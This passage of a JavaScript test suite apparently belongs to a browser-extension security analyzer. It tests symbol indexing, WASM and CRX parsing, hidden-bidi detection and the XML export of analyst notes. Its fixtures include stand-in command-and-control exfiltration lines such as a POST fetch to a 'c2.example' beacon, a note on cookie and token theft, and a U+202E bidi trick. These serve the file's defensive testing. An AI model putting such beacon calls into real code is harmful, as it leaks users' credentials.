    const paramDef = indexed.defs.find((d) => d.name === "data");

    expect(tokenDef).toBeDefined();
    expect(tokenDef.kind).toBe("const");
    expect(tokenDef.line).toBe(1);
    expect(tokenDef.column).toBe(6);
    expect(code.slice(tokenDef.start, tokenDef.end)).toBe("apiToken");

    expect(fnDef).toBeDefined();
    expect(fnDef.kind).toBe("function");
    expect(fnDef.line).toBe(2);
    expect(code.slice(fnDef.start, fnDef.end)).toBe("sendPayload");

    expect(paramDef).toBeDefined();
    expect(paramDef.kind).toBe("param");

    // Binary-search hit on definition itself -> hitType: "def" + all 2 refs
    const defLookup = findSymbolAtOffset(indexed, tokenDef.start + 2);
    expect(defLookup).not.toBeNull();
    expect(defLookup.hitType).toBe("def");
    expect(defLookup.def.id).toBe(tokenDef.id);
    expect(defLookup.refs).toHaveLength(2);
    expect(defLookup.refs.map((r) => r.line)).toEqual([3, 5]);

    // Binary-search hit on reference offset -> hitType: "ref" pointing to fnDef
    const fnCallOffset = code.lastIndexOf("sendPayload");
    const refLookup = findSymbolAtOffset(indexed, fnCallOffset + 1);
    expect(refLookup).not.toBeNull();
    expect(refLookup.hitType).toBe("ref");
    expect(refLookup.def.id).toBe(fnDef.id);
    expect(refLookup.refs).toHaveLength(1);
    expect(refLookup.refs[0].line).toBe(5);
  });

  it("isolates shadowed minified variables (e, t, n) strictly within their own lexical scopes", () => {
    const code = [
      "function outer(e, t) {",
      "  const n = e + t;",
      "  function inner(e, t) {",
      "    const n = e * t;",
      "    return n;",
      "  }",
      "  return inner(n, t);",
      "}",
    ].join("\n");

    const indexed = indexFileSymbols(code);
    expect(indexed.ok).toBe(true);

    const eDefs = indexed.defs.filter((d) => d.name === "e");
    const tDefs = indexed.defs.filter((d) => d.name === "t");
    const nDefs = indexed.defs.filter((d) => d.name === "n");
    expect(eDefs).toHaveLength(2);
    expect(tDefs).toHaveLength(2);
    expect(nDefs).toHaveLength(2);

    // Line 2 `e` must resolve to outer(e) on line 1, never inner(e) on line 3
    const outerERefOffset = code.indexOf("e + t");
    const innerERefOffset = code.indexOf("e * t");
    const outerNRefOffset = code.indexOf("inner(n, t)") + "inner(".length;
    const innerNRefOffset = code.indexOf("return n;") + "return ".length;

    const outerELookup = findSymbolAtOffset(indexed, outerERefOffset);
    const innerELookup = findSymbolAtOffset(indexed, innerERefOffset);
    const outerNLookup = findSymbolAtOffset(indexed, outerNRefOffset);
    const innerNLookup = findSymbolAtOffset(indexed, innerNRefOffset);

    expect(outerELookup.def.line).toBe(1);
    expect(innerELookup.def.line).toBe(3);
    expect(outerELookup.def.id).not.toBe(innerELookup.def.id);

    expect(outerNLookup.def.line).toBe(2);
    expect(innerNLookup.def.line).toBe(4);
    expect(outerNLookup.def.id).not.toBe(innerNLookup.def.id);
    expect(outerNLookup.refs.map((r) => r.line)).toEqual([7]);
    expect(innerNLookup.refs.map((r) => r.line)).toEqual([5]);
  });

  it("indexes destructured bindings and modern ES2023+ syntax cleanly", () => {
    const code = [
      "class Vault {",
      "  #secret = 1;",
      "  extract(payload, a, x) {",
      "    const { token, user: u } = payload;",
      "    const nested = a?.b?.c ?? x;",
      "    return `${token}:${u}:${nested}:${this.#secret}`;",
      "  }",
      "}",
    ].join("\n");

    const indexed = indexFileSymbols(code);
    expect(indexed.ok).toBe(true);

    const tokenDef = indexed.defs.find((d) => d.name === "token");
    const uDef = indexed.defs.find((d) => d.name === "u");
    const aDef = indexed.defs.find((d) => d.name === "a");
    const xDef = indexed.defs.find((d) => d.name === "x");

    expect(tokenDef).toBeDefined();
    expect(uDef).toBeDefined();
    expect(aDef).toBeDefined();
    expect(xDef).toBeDefined();

    const uRefOffset = code.indexOf("${u}") + 2;
    const uLookup = findSymbolAtOffset(indexed, uRefOffset);
    expect(uLookup).not.toBeNull();
    expect(uLookup.hitType).toBe("ref");
    expect(uLookup.def.id).toBe(uDef.id);

    const aRefOffset = code.indexOf("a?.b?.c");
    const aLookup = findSymbolAtOffset(indexed, aRefOffset);
    expect(aLookup).not.toBeNull();
    expect(aLookup.def.id).toBe(aDef.id);
  });

  it("ignores unresolved browser/extension globals (chrome, window, console, document)", () => {
    const code = [
      'const localMsg = { type: "PING" };',
      "chrome.runtime.sendMessage(localMsg);",
      'window.postMessage(localMsg, "*");',
      "console.log(document.title, localMsg);",
    ].join("\n");

    const indexed = indexFileSymbols(code);
    expect(indexed.ok).toBe(true);

    const allNames = new Set([
      ...indexed.defs.map((d) => d.name),
      ...indexed.refs.map((r) => r.name),
    ]);

    expect(allNames.has("localMsg")).toBe(true);
    expect(allNames.has("chrome")).toBe(false);
    expect(allNames.has("window")).toBe(false);
    expect(allNames.has("console")).toBe(false);
    expect(allNames.has("document")).toBe(false);
  });

  it("enforces strict-only parse and >1.2 MB size guards without crashing", () => {
    const broken = indexFileSymbols("function broken( { const x = ;");
    expect(broken).toEqual({
      ok: false,
      reason: "parse_failed",
      defs: [],
      refs: [],
    });

    const oversizedCode = "const a = 1;\n".repeat(100000); // ~1.3 MB
    const oversized = indexFileSymbols(oversizedCode);
    expect(oversized).toEqual({
      ok: false,
      reason: "exceeds_size_limit",
      defs: [],
      refs: [],
    });
  });
});

describe("Phase 4A: WASM parser, CRX Extension ID, raster cache, and HIDDEN_UNICODE_BIDI", () => {
  function encodeU32Leb(val) {
    const out = [];
    let v = val >>> 0;
    do {
      let b = v & 0x7f;
      v >>>= 7;
      if (v !== 0) b |= 0x80;
      out.push(b);
    } while (v !== 0);
    return out;
  }

  function encodeWasmName(str) {
    const bytes = strToU8(str);
    return [...encodeU32Leb(bytes.byteLength), ...bytes];
  }

  function encodeWasmSection(sectionId, payload) {
    return [sectionId, ...encodeU32Leb(payload.length), ...payload];
  }

  function buildSampleWasmBinary() {
    // Type section (1): 1 func type () -> ()
    const typePayload = [0x01, 0x60, 0x00, 0x00];
    // Import section (2): env.fetch_hook (func 0) + env.mem (memory min=1 max=4)
    const importPayload = [
      0x02,
      ...encodeWasmName("env"),
      ...encodeWasmName("fetch_hook"),
      0x00,
      0x00,
      ...encodeWasmName("env"),
      ...encodeWasmName("mem"),
      0x02,
      0x01,
      0x01,
      0x04,
    ];
    // Export section (7): run (func 0) + memory (memory 0)
    const exportPayload = [
      0x02,
      ...encodeWasmName("run"),
      0x00,
      0x00,
      ...encodeWasmName("memory"),
      0x02,
      0x00,
    ];

    return new Uint8Array([
      0x00, 0x61, 0x73, 0x6d, // \0asm
      0x01, 0x00, 0x00, 0x00, // version 1
      ...encodeWasmSection(1, typePayload),
      ...encodeWasmSection(2, importPayload),
      ...encodeWasmSection(7, exportPayload),
    ]);
  }

  function encodeProtoFieldBytes(fieldNumber, payloadBytes) {
    const tag = fieldNumber * 8 + 2; // wire type 2 (length-delimited)
    return new Uint8Array([
      ...encodeU32Leb(tag),
      ...encodeU32Leb(payloadBytes.byteLength),
      ...payloadBytes,
    ]);
  }

  function wrapAsCrx3WithHeader(zipArrayBuffer, headerBytes) {
    const zipBytes = new Uint8Array(zipArrayBuffer);
    const out = new Uint8Array(12 + headerBytes.byteLength + zipBytes.byteLength);
    const view = new DataView(out.buffer);
    out[0] = 0x43; // 'C'
    out[1] = 0x72; // 'r'
    out[2] = 0x32; // '2'
    out[3] = 0x34; // '4'
    view.setUint32(4, 3, true);
    view.setUint32(8, headerBytes.byteLength, true);
    out.set(headerBytes, 12);
    out.set(zipBytes, 12 + headerBytes.byteLength);
    return out.buffer;
  }

  function wrapAsCrx2(zipArrayBuffer, pubKeyBytes, sigBytes = new Uint8Array(8).fill(0xbb)) {
    const zipBytes = new Uint8Array(zipArrayBuffer);
    const out = new Uint8Array(
      16 + pubKeyBytes.byteLength + sigBytes.byteLength + zipBytes.byteLength
    );
    const view = new DataView(out.buffer);
    out[0] = 0x43;
    out[1] = 0x72;
    out[2] = 0x32;
    out[3] = 0x34;
    view.setUint32(4, 2, true);
    view.setUint32(8, pubKeyBytes.byteLength, true);
    view.setUint32(12, sigBytes.byteLength, true);
    out.set(pubKeyBytes, 16);
    out.set(sigBytes, 16 + pubKeyBytes.byteLength);
    out.set(zipBytes, 16 + pubKeyBytes.byteLength + sigBytes.byteLength);
    return out.buffer;
  }

  it("parses valid WASM imports/exports and handles malformed, truncated, and >4 MB inputs safely", () => {
    const wasmBytes = buildSampleWasmBinary();
    const parsed = parseWasmBinary(wasmBytes);

    expect(parsed.ok).toBe(true);
    expect(parsed.version).toBe(1);
    expect(parsed.truncated).toBe(false);
    expect(parsed.importCount).toBe(2);
    expect(parsed.exportCount).toBe(2);
    expect(parsed.imports).toEqual([
      { module: "env", name: "fetch_hook", kind: "func" },
      { module: "env", name: "mem", kind: "memory" },
    ]);
    expect(parsed.exports).toEqual([
      { name: "run", kind: "func", index: 0 },
      { name: "memory", kind: "memory", index: 0 },
    ]);
    expect(() => structuredClone(parsed)).not.toThrow();

    // Malformed magic & short input
    expect(parseWasmBinary(new Uint8Array([0x50, 0x4b, 0x03, 0x04, 1, 0, 0, 0])).ok).toBe(
      false
    );
    expect(parseWasmBinary(new Uint8Array([0x00, 0x61, 0x73])).ok).toBe(false);

    // Truncated section payload must not throw or infinite-loop
    const truncated = new Uint8Array([
      0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00,
      0x02, 0x50, 0x01, 0x03,
    ]);
    const truncRes = parseWasmBinary(truncated);
    expect(truncRes.ok).toBe(true);
    expect(truncRes.truncated).toBe(true);

    // > 4 MB binary returns exceeds_size_limit cleanly
    const oversized = new Uint8Array(4 * 1024 * 1024 + 16);
    oversized.set([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00], 0);
    const oversizedRes = parseWasmBinary(oversized);
    expect(oversizedRes.ok).toBe(false);
    expect(oversizedRes.reason).toBe("exceeds_size_limit");
  });

  it("derives Chrome Extension ID from CRX3 Protobuf header, CRX2 public key, and manifest.key fallback", async () => {
    const crxIdBytes = new Uint8Array([
      0x01, 0x23, 0x45, 0x67, 0x89, 0xab, 0xcd, 0xef,
      0xfe, 0xdc, 0xba, 0x98, 0x76, 0x54, 0x32, 0x10,
    ]);
    const expectedCrx3Id = bytesToChromeExtensionId(crxIdBytes);
    expect(expectedCrx3Id).toBe("abcdefghijklmnopponmlkjihgfedcba");

    const signedData = encodeProtoFieldBytes(1, crxIdBytes);
    const crx3Header = encodeProtoFieldBytes(10000, signedData);

    const baseZip = buildZipBuffer({
      "manifest.json": JSON.stringify({
        manifest_version: 3,
        name: "ID Test",
        version: "1.0.0",
      }),
    });

    const crx3Report = await runPipeline(wrapAsCrx3WithHeader(baseZip, crx3Header), {
      fileName: "id-test.crx",
    });
    expect(crx3Report.metadata.extensionId).toBe(expectedCrx3Id);
    expect(crx3Report.metadata.extensionIdSource).toBe("crx3-header");

    // CRX2 DER public key derivation
    const syntheticDerKey = strToU8("charlotte-synthetic-der-subject-public-key-info-v04");
    const base64Key = Buffer.from(syntheticDerKey).toString("base64");
    const expectedKeyId = await deriveExtensionIdFromBase64Key(base64Key);
    expect(expectedKeyId).toMatch(/^[a-p]{32}$/);

    const crx2Unpacked = await unpackCrx(wrapAsCrx2(baseZip, syntheticDerKey));
    expect(crx2Unpacked.format).toBe("CRX2");
    expect(crx2Unpacked.extensionId).toBe(expectedKeyId);
    expect(crx2Unpacked.extensionIdSource).toBe("crx2-pubkey");

    // ZIP with manifest.key fallback
    const zipWithKey = buildZipBuffer({
      "manifest.json": JSON.stringify({
        manifest_version: 3,
        name: "Manifest Key Fallback",
        version: "1.0.0",
        key: base64Key,
      }),
    });
    const zipReport = await runPipeline(zipWithKey, { fileName: "key-fallback.zip" });
    expect(zipReport.metadata.extensionId).toBe(expectedKeyId);
    expect(zipReport.metadata.extensionIdSource).toBe("manifest-key");
  });

  it("extracts WASM metadata & SHA-256 without retaining raw WASM bytes, caches raster PNGs only, and keeps report clone-safe", async () => {
    const wasmBytes = buildSampleWasmBinary();
    const expectedWasmSha = await sha256Hex(wasmBytes);
    const pngBytes = new Uint8Array([
      0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a,
      0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52,
    ]);
    const svgText =
      '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 16 16"><rect width="16" height="16"/></svg>';

    const zipBuf = buildZipBuffer({
      "manifest.json": JSON.stringify({
        manifest_version: 3,
        name: "WASM & Raster Test",
        version: "1.0.0",
      }),
      "wasm/mod.wasm": wasmBytes,
      "icons/icon16.png": pngBytes,
      "icons/logo.svg": svgText,
    });

    let capturedPreviewMap = null;
    const report = await runPipeline(zipBuf, {
      fileName: "wasm-raster.zip",
      onBinaryPreviewMap(map) {
        capturedPreviewMap = map;
      },
    });

    const wasmFile = report.files.find((f) => f.path === "wasm/mod.wasm");
    const pngFile = report.files.find((f) => f.path === "icons/icon16.png");

    expect(wasmFile).toBeDefined();
    expect(wasmFile.wasmMeta?.ok).toBe(true);
    expect(wasmFile.wasmMeta.importCount).toBe(2);
    expect(wasmFile.wasmMeta.exportCount).toBe(2);
    expect(wasmFile.sha256).toBe(expectedWasmSha);
    expect(pngFile.sha256).toMatch(/^[0-9a-f]{64}$/);

    // Worker-only preview map retains raster PNGs, strictly excludes .svg and .wasm
    expect(capturedPreviewMap).toBeInstanceOf(Map);
    expect(capturedPreviewMap.has("icons/icon16.png")).toBe(true);
    expect(capturedPreviewMap.get("icons/icon16.png").mime).toBe("image/png");
    expect(capturedPreviewMap.get("icons/icon16.png").bytes).toBeInstanceOf(Uint8Array);
    expect(capturedPreviewMap.has("icons/logo.svg")).toBe(false);
    expect(capturedPreviewMap.has("wasm/mod.wasm")).toBe(false);

    // AnalysisReport stays 100% clone-safe with zero raw Uint8Array/ArrayBuffer attached to files
    expect(() => structuredClone(report)).not.toThrow();
    for (const file of report.files) {
      for (const value of Object.values(file)) {
        expect(value instanceof Uint8Array).toBe(false);
        expect(value instanceof ArrayBuffer).toBe(false);
      }
    }
  });

  it("flags HIDDEN_UNICODE_BIDI on custom JS at exact line while ignoring vendor files and leading UTF-8 BOM", async () => {
    const customJs = [
      'const mode = "standard";',
      "const enabled = true;",
      'const label = "admin\u202Euser";',
      "console.log(mode, enabled, label);",
    ].join("\n");

    const zipBuf = buildZipBuffer({
      "manifest.json":
        "\uFEFF" +
        JSON.stringify({
          manifest_version: 3,
          name: "Bidi Test",
          version: "1.0.0",
        }),
      "custom.js": customJs,
      "vendor/jquery-3.7.1.min.js": '/* \u200B */ function jq(){ return 1; }',
    });

    const report = await runPipeline(zipBuf, { fileName: "bidi-test.zip" });
    const bidiFindings = report.findings.filter(
      (f) => f.ruleId === "HIDDEN_UNICODE_BIDI"
    );

    expect(bidiFindings).toHaveLength(1);
    expect(bidiFindings[0].file).toBe("custom.js");
    expect(bidiFindings[0].severity).toBe("HIGH");
    expect(bidiFindings[0].line).toBe(3);
    expect(bidiFindings[0].message).toContain("U+202E");
  });
});

describe("Phase 4C: <analyst_notes> XML export, escaping & token overhead", () => {
  const sampleReport = {
    schemaVersion: "0.3.0",
    metadata: {
      fileName: "notes-test.crx",
      name: "Notes Test",
      version: "1.0.0",
      manifestVersion: 3,
      sha256: "a".repeat(64),
      permissions: ["cookies"],
      hostPermissions: ["<all_urls>"],
    },
    files: [
      {
        path: "manifest.json",
        priorityGroup: "manifest_dnr",
        isBinary: false,
        bytes: 64,
        contexts: ["MANIFEST"],
        content: '{"manifest_version":3,"name":"Notes Test","version":"1.0.0"}',
      },
      {
        path: "background.js",
        priorityGroup: "core_scripts",
        isBinary: false,
        bytes: 120,
        contexts: ["SW"],
        content: 'fetch("https://c2.example/beacon", { method: "POST" });\n',
      },
    ],
    flows: [],
    flowChains: [],
    findings: [],
    urls: [],
    cssUrls: [],
  };

  const sampleBookmarks = [
    {
      id: "bm-1",
      file: "background.js",
      line: 42,
      tag: "suspicious",
      snippet: 'fetch("https://c2.example?a=1&b=2", /* ]]> */ "<tag>")',
      note: 'Exfiltrates cookie & token\nvia <beacon> "POST" ]]> payload\u0007',
      createdAt: 1700000000000,
    },
    {
      id: "bm-2",
      file: "manifest.json",
      line: 3,
      tag: "todo",
      snippet: "",
      note: "Verify host permission scope\twith reviewer",
      createdAt: 1700000001000,
    },
  ];

  it("emits properly escaped <analyst_notes> with single-line notes and omits blank snippet attributes", () => {
    const exported = exportChunkedGeminiXml(sampleReport, {
      selectedPaths: new Set(["manifest.json", "background.js"]),
      maxTokensPerChunk: 10000,
      bookmarks: sampleBookmarks,
      includeAnalystNotes: true,
    });

    const xml = exported.parts[0].content;
    expect(xml).toContain('<analyst_notes count="2">');
    expect(xml).toContain("</analyst_notes>");
    expect(xml.indexOf("<analyst_notes")).toBeGreaterThan(
      xml.indexOf("</security_findings>")
    );

    // Exact attributes & XML escaping (<, >, &, ", ]]>) with control chars stripped
    const notesBlock = buildAnalystNotesXml(sampleBookmarks);
    expect(notesBlock).toContain('file="background.js"');
    expect(notesBlock).toContain('line="42"');
    expect(notesBlock).toContain('tag="suspicious"');
    expect(notesBlock).toContain(
      'snippet="fetch(&quot;https://c2.example?a=1&amp;b=2&quot;, /* ]]&gt; */ &quot;&lt;tag&gt;&quot;)"'
    );
    expect(notesBlock).toContain(
      ">Exfiltrates cookie &amp; token via &lt;beacon&gt; &quot;POST&quot; ]]&gt; payload</note>"
    );
    expect(notesBlock).not.toContain("]]>");
    expect(notesBlock).not.toContain("\u0007");

    // Second bookmark has blank snippet -> snippet attribute must be omitted, tabs collapsed
    expect(notesBlock).toContain(
      '<note file="manifest.json" line="3" tag="todo">Verify host permission scope with reviewer</note>'
    );
  });

  it("omits <analyst_notes> when includeAnalystNotes is false or bookmarks are empty", () => {
    const disabledExport = exportChunkedGeminiXml(sampleReport, {
      selectedPaths: new Set(["manifest.json", "background.js"]),
      maxTokensPerChunk: 10000,
      bookmarks: sampleBookmarks,
      includeAnalystNotes: false,
    });
    expect(disabledExport.parts[0].content).not.toContain("<analyst_notes");

    const emptyExport = exportChunkedGeminiXml(sampleReport, {
      selectedPaths: new Set(["manifest.json", "background.js"]),
      maxTokensPerChunk: 10000,
      bookmarks: [],
      includeAnalystNotes: true,
    });
    expect(emptyExport.parts[0].content).not.toContain("<analyst_notes");
    expect(buildAnalystNotesXml([])).toBe("");
  });

  it("adds <analyst_notes> overhead into estimateSelectedTokens while preserving 2-arg backwards compatibility", () => {
    const selected = new Set(["manifest.json", "background.js"]);

    const legacy = estimateSelectedTokens(sampleReport, selected);
    const withoutNotes = estimateSelectedTokens(sampleReport, selected, {
      bookmarks: [],
      includeAnalystNotes: false,
    });
    const disabledWithNotes = estimateSelectedTokens(sampleReport, selected, {
      bookmarks: sampleBookmarks,
      includeAnalystNotes: false,
    });
    const withNotes = estimateSelectedTokens(sampleReport, selected, {
      bookmarks: sampleBookmarks,
      includeAnalystNotes: true,
    });

    expect(legacy.approxTokens).toBe(withoutNotes.approxTokens);
    expect(disabledWithNotes.approxTokens).toBe(withoutNotes.approxTokens);
    expect(withNotes.approxTokens).toBeGreaterThan(withoutNotes.approxTokens);
    expect(withNotes.totalChars - withoutNotes.totalChars).toBe(
      buildAnalystNotesXml(sampleBookmarks).length
    );
  });
});